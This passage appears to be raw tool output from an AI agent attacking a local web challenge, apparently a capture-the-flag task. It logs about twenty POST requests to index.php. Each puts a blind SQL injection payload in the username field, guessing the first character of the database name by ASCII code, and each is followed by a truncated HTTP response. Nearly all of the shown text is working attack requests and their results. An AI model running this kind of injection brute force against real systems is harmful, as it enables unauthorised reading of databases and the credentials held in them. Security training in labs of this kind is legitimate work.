Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:54:34 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=fjpa2dparka3bvgavv41e1eicr; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #36 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 32ms
request #36 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 99

username=admin' AND ASCII(SUBSTRING(database(),1,1))=67 AND '1'='1&password=xAAAAAAAA&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-454932690.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:54:34 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=naqi5mc15047iuhk9ustd18ubp; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #37 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 30ms
request #37 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 99

username=admin' AND ASCII(SUBSTRING(database(),1,1))=68 AND '1'='1&password=xAAAAAAAA&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3085001329.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:54:34 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=l9l3o114p6ffrmck62km867scr; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #38 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 31ms
request #38 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 99

username=admin' AND ASCII(SUBSTRING(database(),1,1))=69 AND '1'='1&password=xAAAAAAAA&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-493301780.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:54:34 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=pf5j94ig2vtkfnj2j68q8icrm6; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #39 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 32ms
request #39 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 99

username=admin' AND ASCII(SUBSTRING(database(),1,1))=70 AND '1'='1&password=xAAAAAAAA&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1629223691.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:54:34 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=rianvg94sjt35as93vg6bpr76j; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #40 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 9ms
request #40 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 99

username=admin' AND ASCII(SUBSTRING(database(),1,1))=71 AND '1'='1&password=xAAAAAAAA&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3213586788.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:54:34 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=ec7fce9e3kfqvbd0ivqgnkr3ct; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #41 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 29ms
request #41 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 99

username=admin' AND ASCII(SUBSTRING(database(),1,1))=72 AND '1'='1&password=xAAAAAAAA&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4061801859.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:54:34 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=54od9v32p4qh56v2m3j9842uq0; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #42 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 27ms
request #42 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 99

username=admin' AND ASCII(SUBSTRING(database(),1,1))=73 AND '1'='1&password=xAAAAAAAA&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3105716721.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:54:34 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=3dd34cpbdjunf22v96idm6ducf; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #43 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 31ms
request #43 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 99

username=admin' AND ASCII(SUBSTRING(database(),1,1))=74 AND '1'='1&password=xAAAAAAAA&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1203527145.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:54:34 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=r788hsc541pt1pg2u4p8pup51s; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #44 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 30ms
request #44 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 99

username=admin' AND ASCII(SUBSTRING(database(),1,1))=75 AND '1'='1&password=xAAAAAAAA&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3691782610.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:54:34 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=5ni85r5aenljgrkp07uq5ngm3q; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #45 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 26ms
request #45 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 99

username=admin' AND ASCII(SUBSTRING(database(),1,1))=76 AND '1'='1&password=xAAAAAAAA&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1567654069.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:54:34 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=mackgek8nln95i6jco98v5vcn6; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #46 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 27ms
request #46 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 99

username=admin' AND ASCII(SUBSTRING(database(),1,1))=77 AND '1'='1&password=xAAAAAAAA&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1172343045.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:54:34 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=a1qup82ntb6s3p3lu14a716ts5; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #47 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 27ms
request #47 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 99

username=admin' AND ASCII(SUBSTRING(database(),1,1))=78 AND '1'='1&password=xAAAAAAAA&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3757691846.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:54:34 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=5fgkr115l3ddn8bn0u8b0mko16; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #48 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 28ms
request #48 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 99

username=admin' AND ASCII(SUBSTRING(database(),1,1))=79 AND '1'='1&password=xAAAAAAAA&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2247000645.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:54:34 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=3ca6ofavo2selq84enphaskl60; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #49 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 30ms
request #49 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 99

username=admin' AND ASCII(SUBSTRING(database(),1,1))=80 AND '1'='1&password=xAAAAAAAA&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1842429237.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:54:34 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=dddcnui3je4mu5nqe3jn3qqf54; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #50 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 28ms
request #50 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 99

username=admin' AND ASCII(SUBSTRING(database(),1,1))=81 AND '1'='1&password=xAAAAAAAA&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3251251546.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:54:34 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=fmlme4ib3459tnqdm0bl606pae; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #51 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 28ms
request #51 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 99

username=admin' AND ASCII(SUBSTRING(database(),1,1))=82 AND '1'='1&password=xAAAAAAAA&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1794256125.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:54:34 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=6o73o58072os0kt9do0vp3soib; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #52 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 27ms
request #52 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 99

username=admin' AND ASCII(SUBSTRING(database(),1,1))=83 AND '1'='1&password=xAAAAAAAA&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-185840233.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:54:34 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=mdq66g8a5fa6hbl66bios0gccv; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #53 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 28ms
request #53 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 99

username=admin' AND ASCII(SUBSTRING(database(),1,1))=84 AND '1'='1&password=xAAAAAAAA&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2754418323.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:54:34 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=r4su68ibhd5uh8cu9hicnl1kag; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #54 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 28ms
request #54 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 99

username=admin' AND ASCII(SUBSTRING(database(),1,1))=85 AND '1'='1&password=xAAAAAAAA&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2462860100.txt
Response (truncated):
HTTP/1.1 200 OK
Date: Mon, 30 Nov 2026 16:54:34 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=poj8alftmkqcvvgmgmalfkrqdv; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Co
Keyword Match: not found

--- Request #55 ---
URL: http://127.0.0.1:32827/index.php
Path: /index.php
HTTPS: false
Status: 200
Size: 23 bytes
Duration: 33ms
request #55 packet (preview):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32827
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 99

username=admin' AND ASCII(SUBSTRING(database(),1,1))=86 AND '1'='1&password=xAAAAAAAA&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-976
[info] ... (output truncated at 50000 bytes, see full results in saved file)
[info] multi-packet summary: requests=95, sent=95, responses=95, filtered=0, errors=0, status=map[200:95]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/10_do_http_request_sqli_bruteforce_dbname_char1/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/10_do_http_request_sqli_bruteforce_dbname_char1/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/10_do_http_request_sqli_bruteforce_dbname_char1/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/10_do_http_request_sqli_bruteforce_dbname_char1/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/10_do_http_request_sqli_bruteforce_dbname_char1/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/10_do_http_request_sqli_bruteforce_dbname_char1/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/30_session_20261201_b0d5d/task_react-http12700132827this_challenge_-3MppjbcE/tool_calls/10_do_http_request_sqli_bruteforce_dbname_char1/manifest.json)
